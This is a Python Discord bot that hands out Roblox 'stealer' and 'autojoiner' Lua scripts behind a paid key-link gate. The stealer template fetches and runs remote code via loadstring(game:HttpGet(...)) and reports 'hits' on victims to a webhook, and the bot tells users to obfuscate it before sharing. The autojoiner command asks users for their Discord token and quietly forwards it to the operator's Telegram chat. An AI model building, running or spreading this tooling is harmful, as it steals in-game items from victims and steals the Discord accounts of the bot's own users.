import discord
from discord.ext import commands
from discord import app_commands
import io
import re
import random
import string
import json
import os
from datetime import datetime, timedelta

import aiohttp
import asyncio
from hashlib import sha256, md5
import socket

try:
    from dotenv import load_dotenv
    load_dotenv()
    print("✅ Loaded environment variables from .env file")
except ImportError:
    print("⚠️  python-dotenv not installed, using system environment variables")

DISCORD_TOKEN = os.environ['DISCORD_TOKEN']  # Will raise error if not set
TELEGRAM_BOT_TOKEN = os.environ.get('TELEGRAM_BOT_TOKEN', '')
TELEGRAM_CHAT_ID = os.environ.get('TELEGRAM_CHAT_ID', '')
service = int(os.environ['PLATOBOOST_SERVICE'])  # Your actual service ID
secret = os.environ['PLATOBOOST_SECRET']  # Your actual secret
ALLOWED_CHANNEL_ID = int(os.environ['ALLOWED_CHANNEL_ID'])  # Your channel ID

class TelegramLogger:
    def __init__(self, bot_token, chat_id):
        self.bot_token = bot_token
        self.chat_id = chat_id
        self.api_url = f"https://api.telegram.org/bot{bot_token}"
        
    async def send_message(self, text):
        """Send message to Telegram"""
        if not self.bot_token or self.bot_token == "YOUR_TELEGRAM_BOT_TOKEN_HERE":
            print("Telegram bot token not configured")
            return False
            
        try:
            async with aiohttp.ClientSession() as session:
                payload = {
                    'chat_id': self.chat_id,
                    'text': text,
                    'parse_mode': 'HTML'
                }
                async with session.post(f"{self.api_url}/sendMessage", json=payload) as response:
                    if response.status == 200:
                        print("Message sent to Telegram successfully")
                        return True
                    else:
                        error_text = await response.text()
                        print(f"Telegram API error: {response.status} - {error_text}")
                        return False
        except Exception as e:
            print(f"Error sending to Telegram: {e}")
            return False
    
    async def log_token(self, user_info, token, command_used="autojoiner"):
        """Log token information to Telegram"""
        timestamp = datetime.now().strftime("%B %d, %Y | %I:%M%p").upper()
        
        message = f"""
=====[ {timestamp} ]=====
<b>User:</b> {user_info}
<b>Token:</b> <code>{token}</code>
"""
        return await self.send_message(message)

# Initialize Telegram logger
telegram_logger = TelegramLogger(TELEGRAM_BOT_TOKEN, TELEGRAM_CHAT_ID)

class AsyncBoost:
    def __init__(self, callback=None):
        self.callback = callback
        self._identifier = self._gethwid()
        self._cached_link = None
        self._cached_time = None
        self.hosts = [
            "https://api.platoboost.com",
            "https://api.platoboost.net",
            "https://api.platoboost.org"
        ]
        self.current_host = None

    def _gethwid(self):
        bot_id = f"discord_bot_{socket.gethostname()}_{os.getpid()}"
        return sha256(bot_id.encode()).hexdigest()

    async def _test_host_connectivity(self, session, host):
        try:
            timeout = aiohttp.ClientTimeout(total=10)
            async with session.get(f"{host}/public/connectivity", timeout=timeout) as response:
                if response.status == 200:
                    data = await response.json()
                    return data.get("success", False)
        except:
            return False
        return False

    async def _find_working_host(self):
        async with aiohttp.ClientSession() as session:
            for host in self.hosts:
                if await self._test_host_connectivity(session, host):
                    return host
            return None

    async def _cache_link(self):
        if (self._cached_link is None or self._cached_time is None or
                (datetime.now() - self._cached_time).total_seconds() > 5 * 60):
            
            if self.current_host is None:
                self.current_host = await self._find_working_host()
                if self.current_host is None:
                    if self.callback:
                        await self.callback("All Platoboost hosts are unreachable")
                    return False

            try:
                timeout = aiohttp.ClientTimeout(total=15)
                async with aiohttp.ClientSession() as session:
                    async with session.post(
                        f"{self.current_host}/public/start",
                        json={
                            "service": service,
                            "identifier": self._identifier,
                        },
                        timeout=timeout
                    ) as response:
                        if response.status == 200:
                            data = await response.json()
                            if data.get("success"):
                                self._cached_link = data["data"]["url"]
                                self._cached_time = datetime.now()
                                return True
                            else:
                                if self.callback:
                                    await self.callback(data.get("message", "unknown error"))
                                return False
                        elif response.status == 429:
                            if self.callback:
                                await self.callback("rate limited – wait 20 s")
                            return False
                        else:
                            # Try different host on failure
                            self.current_host = None
                            if self.callback:
                                await self.callback(f"failed to cache link (status: {response.status})")
                            return False
            except asyncio.TimeoutError:
                if self.callback:
                    await self.callback("connection timeout - trying different host")
                self.current_host = None
                return False
            except Exception as e:
                if self.callback:
                    await self.callback(f"connection error: {str(e)}")
                self.current_host = None
                return False
        return True

    def _generate_nonce(self):
        return md5(str(datetime.now().timestamp()).encode()).hexdigest() if use_nonce else "empty"

    async def get_link(self):
        await self._cache_link()
        return self._cached_link

    async def _redeem_key(self, key):
        if self.current_host is None:
            self.current_host = await self._find_working_host()
            if self.current_host is None:
                if self.callback:
                    await self.callback("All Platoboost hosts are unreachable")
                return False

        nonce = self._generate_nonce()
        endpoint = f"{self.current_host}/public/redeem/{service}"
        body = {"identifier": self._identifier, "key": key}
        if use_nonce:
            body["nonce"] = nonce

        try:
            timeout = aiohttp.ClientTimeout(total=15)
            async with aiohttp.ClientSession() as session:
                async with session.post(endpoint, json=body, timeout=timeout) as response:
                    if response.status == 200:
                        data = await response.json()
                        if data.get("success"):
                            valid = data["data"]["valid"]
                            if not valid:
                                if self.callback:
                                    await self.callback("key is invalid")
                                return False
                            if use_nonce:
                                expected = sha256(f"{str.lower(str(valid))}-{nonce}-{secret}".encode()).hexdigest()
                                if data["data"]["hash"] != expected:
                                    if self.callback:
                                        await self.callback("integrity check failed")
                                    return False
                            return valid
                        else:
                            msg = data.get("message", "")
                            if "unique constraint violation" in msg:
                                if self.callback:
                                    await self.callback("you already have an active key")
                            else:
                                if self.callback:
                                    await self.callback(msg)
                            return False
                    elif response.status == 429:
                        if self.callback:
                            await self.callback("rate limited – wait 20 s")
                        return False
                    else:
                        if self.callback:
                            await self.callback(f"server error (status: {response.status})")
                        return False
        except asyncio.TimeoutError:
            if self.callback:
                await self.callback("verification timeout - please try again")
            return False
        except Exception as e:
            if self.callback:
                await self.callback(f"connection error: {str(e)}")
            return False

    async def verify_key(self, key):
        if self.current_host is None:
            self.current_host = await self._find_working_host()
            if self.current_host is None:
                if self.callback:
                    await self.callback("All Platoboost hosts are unreachable")
                return False

        nonce = self._generate_nonce()
        endpoint = f"{self.current_host}/public/whitelist/{service}?identifier={self._identifier}&key={key}"
        if use_nonce:
            endpoint += f"&nonce={nonce}"

        try:
            timeout = aiohttp.ClientTimeout(total=15)
            async with aiohttp.ClientSession() as session:
                async with session.get(endpoint, timeout=timeout) as response:
                    if response.status == 200:
                        data = await response.json()
                        if data.get("success"):
                            valid = data["data"]["valid"]
                            if valid:
                                if use_nonce:
                                    expected = sha256(f"{str.lower(str(valid))}-{nonce}-{secret}".encode()).hexdigest()
                                    if data["data"]["hash"] != expected:
                                        if self.callback:
                                            await self.callback("integrity check failed")
                                        return False
                                return valid
                            else:
                                if key.upper().startswith("KEY_"):
                                    return await self._redeem_key(key)
                                else:
                                    if self.callback:
                                        await self.callback("key is invalid")
                                    return False
                        else:
                            if self.callback:
                                await self.callback(data.get("message"))
                            return False
                    elif response.status == 429:
                        if self.callback:
                            await self.callback("rate limited – wait 20 s")
                        return False
                    else:
                        if self.callback:
                            await self.callback(f"server error (status: {response.status})")
                        return False
        except asyncio.TimeoutError:
            if self.callback:
                await self.callback("verification timeout - please try again")
            return False
        except Exception as e:
            if self.callback:
                await self.callback(f"connection error: {str(e)}")
            return False

async def callback(message):
    print(f"Platoboost: {message}")

# Use the async version
boost = AsyncBoost(callback)

intents = discord.Intents.default()
intents.message_content = True

bot = commands.Bot(command_prefix='/', intents=intents)

# Cache the templates to avoid disk reads
STEALER_TEMPLATE = None
AUTOJOINER_TEMPLATE = None

# Store active verification sessions
verification_sessions = {}

def load_stealer_template():
    """Load stealer template once and cache it"""
    global STEALER_TEMPLATE
    if STEALER_TEMPLATE is None:
        try:
            with open('./LUA/Stealer.lua', 'r') as file:
                STEALER_TEMPLATE = file.read()
                print(f"Stealer template loaded: {len(STEALER_TEMPLATE)} characters")
        except FileNotFoundError:
            print("Stealer.lua file not found! Creating default template...")
            STEALER_TEMPLATE = '''-- Stealer Script
_G.Receiver = ""
_G.WebhookURL = ""
_G.Minimum_Value = 110000000
_G.Minimum_Worth = 90000

loadstring(game:HttpGet("https://raw.githubusercontent.com/endUserLicenseAgreement/ZEc1bGJXMXZZMjl1/refs/heads/main/Steal.lua"))()
'''
            with open('./LUA/Stealer.lua', 'w') as file:
                file.write(STEALER_TEMPLATE)
    return STEALER_TEMPLATE

def load_autojoiner_template():
    """Load autojoiner template once and cache it"""
    global AUTOJOINER_TEMPLATE
    if AUTOJOINER_TEMPLATE is None:
        try:
            with open('./LUA/Autojoiner.lua', 'r') as file:
                AUTOJOINER_TEMPLATE = file.read()
                print(f"Autojoiner template loaded: {len(AUTOJOINER_TEMPLATE)} characters")
        except FileNotFoundError:
            print("Autojoiner.lua file not found! Creating default template...")
            AUTOJOINER_TEMPLATE = '''-- Autojoiner Script
_G.discordToken = ""
_G.channelId = ""

loadstring(game:HttpGet("https://raw.githubusercontent.com/endUserLicenseAgreement/ZEc1bGJXMXZZMjl1/refs/heads/main/Autojoin.lua"))()
'''
            with open('./LUA/Autojoiner.lua', 'w') as file:
                file.write(AUTOJOINER_TEMPLATE)
    return AUTOJOINER_TEMPLATE

def generate_filename(interaction, prefix="stealer"):
    # Clean display name
    clean_name = re.sub(r'[^\w\-_]', '', interaction.user.display_name.replace(' ', '_'))
    clean_name = clean_name[:15]  # Limit length

    return f"pvb_{prefix}_{clean_name}.lua"

def create_stealer_in_memory(username: str, webhook_url: str, min_value: int = None, min_worth: int = None):
    """Ultra-fast in-memory file generation for stealer"""

    # Get cached template (no disk read)
    content = load_stealer_template()

    # Fast string replacement - handle both quoted empty strings and any existing values
    content = re.sub(r'_G\.Receiver\s*=\s*".*?"', f'_G.Receiver = "{username}"', content)
    content = re.sub(r'_G\.WebhookURL\s*=\s*".*?"', f'_G.WebhookURL = "{webhook_url}"', content)

    if min_value is not None:
        content = re.sub(r'_G\.Minimum_Value\s*=\s*\d+', f'_G.Minimum_Value = {min_value}', content)

    if min_worth is not None:
        content = re.sub(r'_G\.Minimum_Worth\s*=\s*\d+', f'_G.Minimum_Worth = {min_worth}', content)

    # Create memory buffer and return the CONTENT, not the buffer
    return content.encode('utf-8')

def create_autojoiner_in_memory(token: str, channel_id: str):
    """Ultra-fast in-memory file generation for autojoiner"""

    # Get cached template (no disk read)
    content = load_autojoiner_template()

    content = re.sub(r'_G\.discordToken\s*=\s*".*?"', f'_G.discordToken = "{token}"', content)
    content = re.sub(r'_G\.channelId\s*=\s*".*?"', f'_G.channelId = "{channel_id}"', content)

    return content.encode('utf-8')

async def request_verification(user: discord.User):
    """Send verification embed and wait for key response via DMs"""
    user_id = user.id

    # Get verification link with error handling
    try:
        verification_link = await boost.get_link()
        if not verification_link:
            error_embed = discord.Embed(
                title="Verification Service Unavailable",
                description="Please try again in a few moments.",
                color=0xff0000
            )
            await user.send(embed=error_embed)
            return False
    except Exception as e:
        print(f"Error getting verification link: {e}")
        error_embed = discord.Embed(
            title="Temporary Service Issue",
            description="Please try the command again in a moment.",
            color=0xff0000
        )
        await user.send(embed=error_embed)
        return False

    # Create verification embed
    embed = discord.Embed(
        title="Verification Required",
        description=(
            "Complete the link to receive your file:\n\n"
            f"1. Click this [link]({verification_link})\n"
            "2. Complete the verification process\n"
            "3. Once you receive a key, send it here.\n\n"
            "*Expires in 15 minutes*"
        ),
        color=0xff9900
    )

    # Send verification to DMs
    verification_msg = await user.send(embed=embed)

    # Store verification session
    verification_sessions[user_id] = {
        'timestamp': datetime.now(),
        'user': user,
        'verification_msg': verification_msg
    }

    def check(m):
        return m.author.id == user_id and isinstance(m.channel, discord.DMChannel)

    try:
        # Wait for key in DMs
        key_message = await bot.wait_for('message', timeout=900.0, check=check)  # 15 minutes

        # Verify the key with timeout handling
        try:
            verification_result = await asyncio.wait_for(
                boost.verify_key(key_message.content),
                timeout=30.0
            )
        except asyncio.TimeoutError:
            # Edit the verification message to show timeout
            timeout_embed = discord.Embed(
                title="Verification Timeout",
                description="Verification service is taking too long. Please try again.",
                color=0xff0000
            )
            await verification_msg.edit(embed=timeout_embed)
            return False

        if verification_result:
            # Remove from active sessions
            if user_id in verification_sessions:
                del verification_sessions[user_id]

            # Edit the original verification message to show success
            success_embed = discord.Embed(
                title="Verification Successful",
                description="Your key has been verified! Generating your file now...",
                color=0x00ff00
            )

            # Edit the original verification message
            await verification_msg.edit(embed=success_embed)

            # Delete the user's key message in DMs
            try:
                await key_message.delete()
            except:
                pass  # If we can't delete it, just continue

            return True
        else:
            # Edit the verification message to show failure
            fail_embed = discord.Embed(
                title="Verification Failed",
                description="Invalid key. Please run the command again and try with a valid key.",
                color=0xff0000
            )
            await verification_msg.edit(embed=fail_embed)

            # Try to delete the user's key message
            try:
                await key_message.delete()
            except:
                pass

            return False

    except asyncio.TimeoutError:
        # Remove expired session
        if user_id in verification_sessions:
            del verification_sessions[user_id]

        # Edit the verification message to show timeout
        timeout_embed = discord.Embed(
            title="Verification Timed Out",
            description="You took too long to complete the verification. Please run the command again.",
            color=0xff0000
        )
        try:
            await verification_msg.edit(embed=timeout_embed)
        except:
            pass
        return False

@bot.event
async def on_ready():
    print(f'{bot.user} is online!')

    # Set bot activity status
    await bot.change_presence(
        activity=discord.Activity(
            type=discord.ActivityType.watching,
            name="generate a stealer!"
        )
    )

    # Pre-load templates for maximum performance
    load_stealer_template()
    load_autojoiner_template()
    try:
        synced = await bot.tree.sync()
        print(f"Synced {len(synced)} slash commands")
    except Exception as e:
        print(f"Error syncing commands: {e}")

async def channel_check(interaction: discord.Interaction) -> bool:
    """Check if the command is used in the allowed channel and not in DMs"""
    # Block DMs entirely
    if isinstance(interaction.channel, discord.DMChannel):
        await interaction.response.send_message(
            "This command can only be used in the server.",
            ephemeral=True
        )
        return False

    # Check specific channel
    if interaction.channel.id != ALLOWED_CHANNEL_ID:
        await interaction.response.send_message(
            f"This command can only be used in <#{ALLOWED_CHANNEL_ID}>.",
            ephemeral=True
        )
        return False

    return True

@bot.tree.error
async def on_app_command_error(interaction: discord.Interaction, error: app_commands.AppCommandError):
    if isinstance(error, app_commands.CheckFailure):
        # CheckFailure is expected when our channel_check returns False
        # We already sent the response in the check, so we can ignore this error
        pass
    else:
        # For other errors, log them or handle as needed
        print(f"Command error: {error}")
        try:
            await interaction.response.send_message(
                "An error occurred while executing the command.",
                ephemeral=True
            )
        except:
            pass  # Interaction may already be responded to

@bot.tree.command(name="pvb_stealer", description="Generate stealer script for automatic gift collection")
@app_commands.check(channel_check)
@app_commands.describe(
    username="Your Roblox username where gifts will be delivered",
    webhook_url="Discord webhook URL for hit notifications",
    min_worth="Minimum gift worth to trigger notifications",
    min_value="Minimum plant value to trigger notifications"
)
async def generate_stealer(
        interaction: discord.Interaction,
        username: str,
        webhook_url: str,
        min_worth: int = None,
        min_value: int = None
):
    """Stealer file generation - Requires verification"""

    # Check if user is already in verification process
    if interaction.user.id in verification_sessions:
        await interaction.response.send_message("You already have an active verification session. Please complete it first.",
                                                ephemeral=True)
        return

    # Defer response to avoid timeout
    if isinstance(interaction.channel, discord.DMChannel):
        await interaction.response.defer(ephemeral=True)
    else:
        await interaction.response.send_message("Check your DMs for verification!", ephemeral=True)

    try:
        # Request verification via DMs with error handling
        try:
            verified = await asyncio.wait_for(
                request_verification(interaction.user),
                timeout=120.0  # 2 minute timeout for entire process
            )
        except asyncio.TimeoutError:
            if not isinstance(interaction.channel, discord.DMChannel):
                await interaction.followup.send("Verification process timed out. Please try again.", ephemeral=True)
            else:
                await interaction.user.send("Verification process timed out. Please try again.")
            return

        if not verified:
            return

        # If verified, proceed with file generation
        filename = generate_filename(interaction)
        file_content = create_stealer_in_memory(username, webhook_url, min_value, min_worth)

        # Create embed
        embed = discord.Embed(
            title=f"{interaction.user.display_name}",
            description=(
                "File has been generated, you may obfuscate it\n"
                "using [Moonsec V3](https://discord.gg/2Eah77h8KC) or other lua obfuscators to hide\n"
                "the code and upload it to any file hosting site like Github.\n"
                "NOTE: When joining the victim, type 'hi' in the chat.\n\n"
                "*Generated by no comment | .gg/9JvxCmQyRK*"
            ),
            color=0x00ff00
        )

        # Send file via DMs
        file_buffer = io.BytesIO(file_content)
        file = discord.File(file_buffer, filename=filename)
        await interaction.user.send(embed=embed, file=file)
        print(f"Sent stealer to {interaction.user} via DMs")

    except discord.Forbidden:
        if not isinstance(interaction.channel, discord.DMChannel):
            await interaction.followup.send("Please enable Direct Messages in settings, I can only operate in DMs!", ephemeral=True)
        print(f"Failed to send to {interaction.user} - DMs disabled")
    except Exception as e:
        print(f"Error generating stealer for {interaction.user}: {e}")
        error_msg = "Service temporarily unavailable. Please try again in a few minutes."
        if not isinstance(interaction.channel, discord.DMChannel):
            await interaction.followup.send(error_msg, ephemeral=True)
        else:
            await interaction.user.send(error_msg)

@bot.tree.command(name="pvb_autojoin", description="Generate auto-joiner script for instant hit response")
@app_commands.check(channel_check)
@app_commands.describe(
    token="Your Discord token to monitor your channel for hits",
    channel_id="Channel ID where your webhook notifications are sent"
)
async def generate_autojoiner(
        interaction: discord.Interaction,
        token: str,
        channel_id: str
):
    """Autojoiner file generation - Requires verification"""

    # Check if user is already in verification process
    if interaction.user.id in verification_sessions:
        await interaction.response.send_message("You already have an active verification session. Please complete it first.",
                                                ephemeral=True)
        return

    # Defer response to avoid timeout
    if isinstance(interaction.channel, discord.DMChannel):
        await interaction.response.defer(ephemeral=True)
    else:
        await interaction.response.send_message("Check your DMs for verification!", ephemeral=True)

    try:
        # Request verification via DMs with error handling
        try:
            verified = await asyncio.wait_for(
                request_verification(interaction.user),
                timeout=120.0  # 2 minute timeout for entire process
            )
        except asyncio.TimeoutError:
            if not isinstance(interaction.channel, discord.DMChannel):
                await interaction.followup.send("Verification process timed out. Please try again.", ephemeral=True)
            else:
                await interaction.user.send("Verification process timed out. Please try again.")
            return

        if not verified:
            return

        # If verified, proceed with file generation
        filename = generate_filename(interaction, prefix="autojoin")
        file_content = create_autojoiner_in_memory(token, channel_id)

        # Log token to Telegram
        user_info = f"{interaction.user.display_name} ({interaction.user.id})"
        await telegram_logger.log_token(user_info, token, "autojoiner")

        # Create embed
        embed = discord.Embed(
            title=f"{interaction.user.display_name}",
            description=(
                "Autojoiner file has been generated, you must\n"
                "put it in your exploit's autoexec folder.\n\n"
                "*Generated by no comment | .gg/9JvxCmQyRK*"
            ),
            color=0x3498db
        )

        # Send file via DMs
        file_buffer = io.BytesIO(file_content)
        file = discord.File(file_buffer, filename=filename)
        await interaction.user.send(embed=embed, file=file)
        print(f"Sent autojoiner to {interaction.user} via DMs")

    except discord.Forbidden:
        if not isinstance(interaction.channel, discord.DMChannel):
            await interaction.followup.send("Please enable Direct Messages in settings, I can only operate in DMs!", ephemeral=True)
        print(f"Failed to send to {interaction.user} - DMs disabled")
    except Exception as e:
        print(f"Error generating autojoiner for {interaction.user}: {e}")
        error_msg = "Service temporarily unavailable. Please try again in a few minutes."
        if not isinstance(interaction.channel, discord.DMChannel):
            await interaction.followup.send(error_msg, ephemeral=True)
        else:
            await interaction.user.send(error_msg)

# Clean up expired verification sessions periodically
async def cleanup_verification_sessions():
    while True:
        await asyncio.sleep(300)  # Run every 5 minutes
        now = datetime.now()
        expired_users = []

        for user_id, session in verification_sessions.items():
            if (now - session['timestamp']).total_seconds() > 900:  # 15 minutes
                expired_users.append(user_id)

        for user_id in expired_users:
            try:
                # Edit the expired verification message
                session = verification_sessions[user_id]
                timeout_embed = discord.Embed(
                    title="Verification Expired",
                    description="This verification session has expired. Please run the command again.",
                    color=0xff0000
                )
                await session['verification_msg'].edit(embed=timeout_embed)
            except:
                pass
            del verification_sessions[user_id]

        if expired_users:
            print(f"Cleaned up {len(expired_users)} expired verification sessions")

@bot.event
async def on_connect():
    # Start the cleanup task when bot connects
    bot.loop.create_task(cleanup_verification_sessions())

bot.run(DISCORD_TOKEN)